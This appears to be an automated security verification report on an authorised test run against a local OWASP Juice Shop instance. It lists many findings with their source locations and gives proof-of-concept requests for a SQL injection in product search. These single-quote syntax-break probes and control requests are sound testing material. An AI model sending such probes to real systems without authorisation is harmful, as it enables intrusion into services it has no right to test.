# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20261219-185623/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-19 19:39 UTC · AppSec Verifier 0.1.0a1 (4ad2cca3, 2026-12-19) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-19 19:39 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Status** Partial · time limit reached
- **Coverage** 17/78 scheduled findings started (21%) · 21/87 runs including variants
- **Undecided** 7 insufficient evidence · 5 other · 1 limit reached (by attempt)
- **Test agent** 185 model calls · 1206.23s · $4.4835 at API prices
- **Technical QA** 21 model calls · 275.83s · $1.3898 at API prices
- **Presentation** 16 model calls · 158.71s · $0.6755 at API prices
- **Evidence QA** 6 model calls · 53.84s · $0.2837 at API prices

## Summary

🟥 **5 verified** · 🟨 11 undecided · ▫ 65 not tested · 63 unsupported or incomplete · 144 of 144 findings selected

**Confirmed by assessment severity** 3 critical · 2 medium

**Findings requiring review (4)**

- [T-041](#t-041) · Technical QA needs attention
- [T-042](#t-042) · Technical QA needs attention
- [T-029](#t-029) · Technical QA needs attention
- [T-095](#t-095) · Technical QA needs attention

**Coverage gaps** 63 unsupported or incomplete · 61 time limit · 3 missing prerequisites · 1 other or unknown

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 4 | 4 | 3 | 0 | 1 | 0 | 0 |
| NoSQL injection | 6 | 6 | 2 | 0 | 4 | 0 | 0 |
| Cross-Site Scripting (XSS) | 15 | 6 | 0 | 0 | 6 | 0 | 9 |
| Code injection | 4 | 0 | 0 | 0 | 0 | 0 | 4 |
| Other | 63 | 0 | 0 | 0 | 0 | 0 | 63 |
| Access control | 41 | 0 | 0 | 0 | 0 | 0 | 41 |
| Path traversal | 4 | 0 | 0 | 0 | 0 | 0 | 4 |
| Server-Side Request Forgery (SSRF) | 2 | 0 | 0 | 0 | 0 | 0 | 2 |
| Template injection | 1 | 0 | 0 | 0 | 0 | 0 | 1 |
| Session cookies | 3 | 0 | 0 | 0 | 0 | 3 | 0 |
| Open redirect | 1 | 0 | 0 | 0 | 0 | 0 | 1 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### SQL injection · 3 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-005](#t-005) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-035](#t-035) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-011](#t-011) · SQL injection in login query enables authentication bypass — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided | [T-012](#t-012) · SQL injection in login query — routes/login.ts:34 | 🔴 Critical | No proof: the test ran, but the controls stopped at step 6, where control 'break ' #1' got no answer. |

### NoSQL injection · 2 of 6 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-119](#t-119) · NoSQL operator injection in review update — routes/updateProductReviews.ts:18 | **🟡 Medium → 🟠 High** | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-158](#t-158) · Review update without ownership check — routes/updateProductReviews.ts:18 | 🟡 Medium | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided (2 variants) | [T-040](#t-040) · NoSQL $where injection in product reviews and order tracking | 🟠 High | No proof: the test ran, but the complementary true predicates did not produce the same observation. |
| 🟨 Undecided (2 variants) · Technical QA needs attention | [T-041](#t-041) · NoSQL where injection in product reviews — routes/showProductReviews.ts:36 | 🟠 High | No proof: the test ran, but the true predicates produced an empty observation; choose a signal present when the condition holds. |
| 🟨 Undecided (2 variants) · Technical QA needs attention | [T-042](#t-042) · NoSQL where injection in order tracking — routes/trackOrder.ts:18 | 🟠 High | No proof: the test ran, but the complementary true predicates did not produce the same observation. |
| 🟨 Undecided | [T-118](#t-118) · NoSQL operator injection in review like — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 14, where control 'baseline #1' got no answer. |

### Cross-Site Scripting (XSS) · 0 of 6 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-028](#t-028) · Stored XSS in about page feedback gallery — about.component.ts:120 | 🟠 High | Agent's assessment: Source analysis confirms feedback.comment is concatenated into HTML and rendered via bypassSecurityTrustHtml+innerHTML in about.component.ts (lines 118-120), consistent with the stored XSS mechanism d |
| 🟨 Undecided · Technical QA needs attention | [T-029](#t-029) · Stored XSS in administration feedback table — administration.component.ts:92 | 🟠 High | Agent's assessment: Source confirms the sink: administration.component.ts bypasses Angular sanitization via bypassSecurityTrustHtml on feedback.comment and binds it with innerHTML in the admin table/detail dialog, so sto |
| 🟨 Undecided | [T-030](#t-030) · DOM XSS — search-result.component.ts:146 | 🟠 High | Agent's assessment: Source confirms the sink: filterTable() at search-result.component.ts:146 passes the unsanitized q query parameter through bypassSecurityTrustHtml and binds it via innerHTML, with the route registered |
| 🟨 Undecided (2 variants) | [T-003](#t-003) · Angular Sanitizer Bypass XSS | 🟡 Medium | Agent's assessment: Source review found searchValue is typed as SafeHtml and bound via [innerHTML] in search-result.component.html, but no live assignment in search-result.component.ts was located that passes the query p |
| 🟨 Undecided | [T-103](#t-103) · Stored XSS — administration.component.ts:74 | 🟡 Medium | Agent's assessment: The sink (innerHTML via bypassSecurityTrustHtml on user.email) was confirmed present in source (step 1). |
| 🟨 Undecided | [T-104](#t-104) · DOM XSS — data-export.component.ts:72 | 🟡 Medium | Limit reached: the run's time limit; raise it with --max-duration. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-119](#t-119) confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-004"></a>T-004 · Passkey login issues session despite failed verification — routes/passkey.ts:222 | 🔴 Critical | no test method for CWE-287 |
| <a id="t-010"></a>T-010 · Broken authorization | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-013"></a>T-013 · Code injection — routes/userProfile.ts:65 | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-027"></a>T-027 · Hardcoded JWT signing key and HMAC secrets in source — lib/insecurity.ts:21 | 🔴 Critical | no test method for CWE-798 |
| <a id="t-081"></a>T-081 · Registration accepts a client-chosen role — server.ts:452 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-001"></a>T-001 · Security Answer Password Reset Takeover | 🟠 High | no test method for CWE-640 |
| <a id="t-002"></a>T-002 · Session JWT in Browser Storage | 🟠 High | no test method for CWE-922 |
| <a id="t-014"></a>T-014 · OAuth implicit flow without state, nonce or PKCE — login.component.ts:173 | 🟠 High | no test method for CWE-345 |
| <a id="t-015"></a>T-015 · Password reset accepts a security-question answer | 🟠 High | no test method for CWE-640 |
| <a id="t-018"></a>T-018 · Predictable password derived from email for OAuth — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-020"></a>T-020 · Chat trusts unverified JWT payload for identity — routes/chat.ts:45 | 🟠 High | no test method for CWE-347 |
| <a id="t-022"></a>T-022 · JWT verify call missing algorithms allowlist | 🟠 High | no test method for CWE-347 |
| <a id="t-023"></a>T-023 · Password change skips current password check — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-024"></a>T-024 · Password change skips current password — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-640 |
| <a id="t-031"></a>T-031 · Wallet top-up credits arbitrary amount without payment — routes/wallet.ts:27 | 🟠 High | no test method for CWE-20 |
| <a id="t-032"></a>T-032 · Data erasure layout parameter allows server file read and path traversal | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-033"></a>T-033 · Zip entry path traversal in complaint upload — routes/fileUpload.ts:34 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-034"></a>T-034 · Zip slip in complaint upload extraction — routes/fileUpload.ts:34 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-036"></a>T-036 · Basket item update lacks ownership check — routes/basketItems.ts:68 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-039"></a>T-039 · Security answer creation accepts owner ID from body — server.ts:425 | 🟠 High | no test method for CWE-915 |
| <a id="t-043"></a>T-043 · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-044"></a>T-044 · Unsalted MD5 used for password hashing | 🟠 High | no test method for CWE-328 |
| <a id="t-045"></a>T-045 · Unauthenticated memories listing includes user records — routes/memory.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-046"></a>T-046 · Unauthenticated listing of logs and encryption keys — server.ts:304 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-047"></a>T-047 · Key and log files served without authentication — routes/keyServer.ts:14 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-048"></a>T-048 · XML external entity processing enabled in parser — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-049"></a>T-049 · XML upload parsed with external entities enabled — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-050"></a>T-050 · XML external entity expansion in file upload parser — lib/xml.ts:38 | 🟠 High | no test method for CWE-611 |
| <a id="t-052"></a>T-052 · Hardcoded TLS private key in Terraform — networking.tf:171 | 🟠 High | no test method for CWE-798 |
| <a id="t-053"></a>T-053 · Hardcoded TLS private key in Terraform — terraform/networking.tf:171 | 🟠 High | no test method for CWE-798 |
| <a id="t-054"></a>T-054 · Logs, key and quarantine files served without authentication — server.ts:306 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-055"></a>T-055 · Any authenticated user can list all complaints — server.ts:411 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-056"></a>T-056 · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-057"></a>T-057 · Server-side request forgery — routes/profileImageUrlUpload.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-058"></a>T-058 · Session cookie set without HttpOnly, Secure — routes/updateUserProfile.ts:42 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-059"></a>T-059 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-060"></a>T-060 · Sandbox escape risk in B2B order evaluation — routes/b2bOrder.ts:23 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-061"></a>T-061 · Code injection — routes/userProfile.ts:65 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-062"></a>T-062 · Deluxe upgrade skips payment for unknown payment modes — routes/deluxe.ts:43 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-063"></a>T-063 · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-064"></a>T-064 · Review update lacks author ownership check — routes/updateProductReviews.ts:18 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-065"></a>T-065 · Basket items are accessible without ownership check — server.ts:389 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-066"></a>T-066 · Any logged-in user can delete any feedback — server.ts:391 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-067"></a>T-067 · User record read lacks ownership check — server.ts:395 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-068"></a>T-068 · Basket item update lacks ownership check — server.ts:456 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-073"></a>T-073 · Basket read, checkout and coupon routes lack ownership check — server.ts:640 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-074"></a>T-074 · IDOR / broken object-level authorization — server.ts:641 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-075"></a>T-075 · IDOR / broken object-level authorization — server.ts:642 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-077"></a>T-077 · Any authenticated user can list all user accounts — server.ts:393 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-078"></a>T-078 · Product update route has no authorization guard — server.ts:399 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-079"></a>T-079 · Product update endpoint registered without authorization — server.ts:540 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-080"></a>T-080 · Sensitive REST route registered without authentication — server.ts:679 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-082"></a>T-082 · Address update lacks ownership check — server.ts:480 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-083"></a>T-083 · User list readable by any authenticated caller — server.ts:638 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-116"></a>T-116 · Complaint creation accepts caller-chosen UserId — server.ts:412 | 🟠 High | no test method for CWE-915 |
| <a id="t-124"></a>T-124 · Unauthenticated WebSocket Channel | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-182"></a>T-182 · User gains more rights than intended — server.ts:450 | 🟠 High | no test method for CWE-269 |
| <a id="t-084"></a>T-084 · Open redirect | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-085"></a>T-085 · OAuth implicit flow without state or nonce — login.component.ts:173 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-086"></a>T-086 · Product reviews accept unauthenticated — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-290 |
| <a id="t-087"></a>T-087 · Spoofable rate-limit key on password reset — server.ts:376 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-088"></a>T-088 · Password change accepts passwords with no strength — routes/changePassword.ts:19 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-089"></a>T-089 · 2FA code and security answer guessing without per-account — routes/2fa.ts:31 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-090"></a>T-090 · Second-factor verification limit is bypassable — server.ts:489 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-091"></a>T-091 · Login route has no attempt limiting — server.ts:633 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-092"></a>T-092 · Token verify helper accepts expired tokens — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-345 |
| <a id="t-093"></a>T-093 · Token verify helper does not pin the algorithm — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-094"></a>T-094 · Password reset enforces no strength policy — routes/resetPassword.ts:26 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-095"></a>T-095 · Setter sanitization skipped when challenge flag enabled — models/product.ts:61 | 🟡 Medium | no answered target request supports the proposed verdict |
| <a id="t-096"></a>T-096 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-097"></a>T-097 · Remote install script piped to shell in deploy job — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-098"></a>T-098 · Dependency Install Scripts Run at Build Time — Dockerfile:5 | 🟡 Medium | no test method for CWE-506 |
| <a id="t-099"></a>T-099 · Unaudited npm Lifecycle Script — package.json:56 | 🟡 Medium | no test method for CWE-506 |
| <a id="t-100"></a>T-100 · Mutable GitHub Action references receive repository token | 🟡 Medium | no test method for CWE-829 |
| <a id="t-101"></a>T-101 · Container base images not pinned by digest | 🟡 Medium | no test method for CWE-1104 |
| <a id="t-102"></a>T-102 · Unpinned global npm tools in release packaging — release.yml:58 | 🟡 Medium | no test method for CWE-1357 |
| <a id="t-105"></a>T-105 · Script injection — data-export.component.ts:72 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-106"></a>T-106 · DOM XSS from JWT claim rendered as trusted HTML — last-login-ip.component.ts:40 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-107"></a>T-107 · XSS — last-login-ip.component.ts:40 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-108"></a>T-108 · Stored XSS — search-result.component.ts:113 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-109"></a>T-109 · Reflected XSS in order tracking result — track-result.component.ts:49 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-110"></a>T-110 · Client expression evaluated in notevil sandbox — routes/b2bOrder.ts:23 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-111"></a>T-111 · Null byte bypasses FTP file type allowlist — routes/fileServer.ts:27 | 🟡 Medium | no test method for CWE-158 |
| <a id="t-112"></a>T-112 · Cookie-authenticated state changes lack CSRF — routes/updateUserProfile.ts:17 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-113"></a>T-113 · Cross-site request forgery on profile update — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-114"></a>T-114 · Feedback submission accepts a client-chosen UserId — server.ts:432 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-115"></a>T-115 · Wallet top-up credits arbitrary body-supplied balance — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-117"></a>T-117 · Recycle creation accepts caller-chosen UserId and AddressId — server.ts:416 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-120"></a>T-120 · Stored review text enters model tool results — routes/chat.ts:150 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-121"></a>T-121 · Chat accepts client-supplied roles and history — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-122"></a>T-122 · Unsanitized client IP header stored for later display — routes/saveLoginIp.ts:32 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-123"></a>T-123 · Security answers hashed with hardcoded static HMAC — models/securityAnswer.ts:45 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-125"></a>T-125 · Passwords sent in GET query string on change — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-126"></a>T-126 · OAuth access token exposed in URL fragment and query string — user.service.ts:68 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-127"></a>T-127 · Session JWT kept in localStorage and script-set cookie — login.component.ts:150 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-128"></a>T-128 · Arbitrary file read — routes/dataErasure.ts:107 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-129"></a>T-129 · Unauthenticated log directory and file serving — routes/logfileServer.ts:14 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-130"></a>T-130 · User enumeration — routes/securityQuestion.ts:21 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-131"></a>T-131 · Prometheus metrics exposed without authentication — server.ts:714 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-132"></a>T-132 · ALB HTTP listener forwards plaintext traffic — networking.tf:160 | 🟡 Medium | no test method for CWE-319 |
| <a id="t-133"></a>T-133 · JSONP whoami endpoint exposes user data cross-origin — routes/currentUser.ts:58 | 🟡 Medium | no test method for CWE-346 |
| <a id="t-134"></a>T-134 · Null byte bypasses ftp file type allow-list — routes/fileServer.ts:32 | 🟡 Medium | no test method for CWE-626 |
| <a id="t-135"></a>T-135 · Data export matches orders by masked email | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-136"></a>T-136 · Order tracking returns orders without ownership check — routes/trackOrder.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-137"></a>T-137 · Recycle records readable by any caller by ID — server.ts:418 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-138"></a>T-138 · Compute Resource With a Public IP Address | 🟡 Medium | no test method for CWE-668 |
| <a id="t-139"></a>T-139 · Any authenticated user can list all accounts — routes/authenticatedUsers.ts:12 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-140"></a>T-140 · Untyped socket payloads can throw unhandled — registerWebsocketEvents.ts:45 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-141"></a>T-141 · Unbounded wallet set growth and listener creation race — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-142"></a>T-142 · Unbounded LLM consumption on public chat — routes/chat.ts:204 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-143"></a>T-143 · Disk upload for memories has no size limit — server.ts:738 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-144"></a>T-144 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-145"></a>T-145 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-146"></a>T-146 · Image captcha check fails open — routes/imageCaptcha.ts:52 | 🟡 Medium | no test method for CWE-636 |
| <a id="t-147"></a>T-147 · Basket retrieval lacks ownership check — routes/basket.ts:19 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-148"></a>T-148 · Basket coupon update lacks ownership check — routes/coupon.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-149"></a>T-149 · Basket checkout lacks ownership check — routes/order.ts:35 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-150"></a>T-150 · Deluxe upgrade succeeds without payment — routes/deluxe.ts:43 | 🟡 Medium | no test method for CWE-841 |
| <a id="t-151"></a>T-151 · Any authenticated user can create products — server.ts:399 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-152"></a>T-152 · Hint update route has no authorization guard — server.ts:407 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-153"></a>T-153 · Admin application configuration served without authentication — server.ts:644 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-154"></a>T-154 · Unauthenticated review creation accepts author from request body — server.ts:671 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-155"></a>T-155 · Metrics endpoint exposed without authentication — server.ts:714 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-156"></a>T-156 · Basket ownership check bypassed by duplicate BasketId — routes/basketItems.ts:42 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-157"></a>T-157 · Coupon discount cap enforced only in prompt — routes/chat.ts:180 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-159"></a>T-159 · Chatbot coupon tool callable without server-side limits — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-162"></a>T-162 · Sanitizer bypass on CAPTCHA HTML rendered — data-export.component.ts:58 | 🟢 Low | the run's time limit was reached by an earlier finding |
| <a id="t-163"></a>T-163 · Unquoted attribute interpolation in erasure form — views/dataErasureForm.hbs:38 | 🟢 Low | the run's time limit was reached by an earlier finding |

## Tested findings

### SQL injection

<a id="t-005"></a>
#### 🟥 T-005 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-19 19:40 UTC | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **4** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **10** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-1.png](evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-2.png](evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-005-879ca3f950973632-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 4. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 6, 8, 11, 12, 13, 14.

```text
Test agent's account: An unauthenticated attacker sends a single quote in the q parameter of the product search endpoint, which breaks the raw SQL query built by string concatenation and causes a database engine error (HTTP 500). Escaping the quote restores a valid query (HTTP 200), proving the input alters SQL syntax rather than being treated as literal data — confirming SQL injection.
```

**Attack · step 3** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Single quote in q causes SQL syntax break
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Escaped quote restores valid query
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat of single-quote break (2nd run)
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of escaped-quote balance (2nd run)
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Double-quote control, no break
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
Test agent: Backtick control, no break
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 8** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 12** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
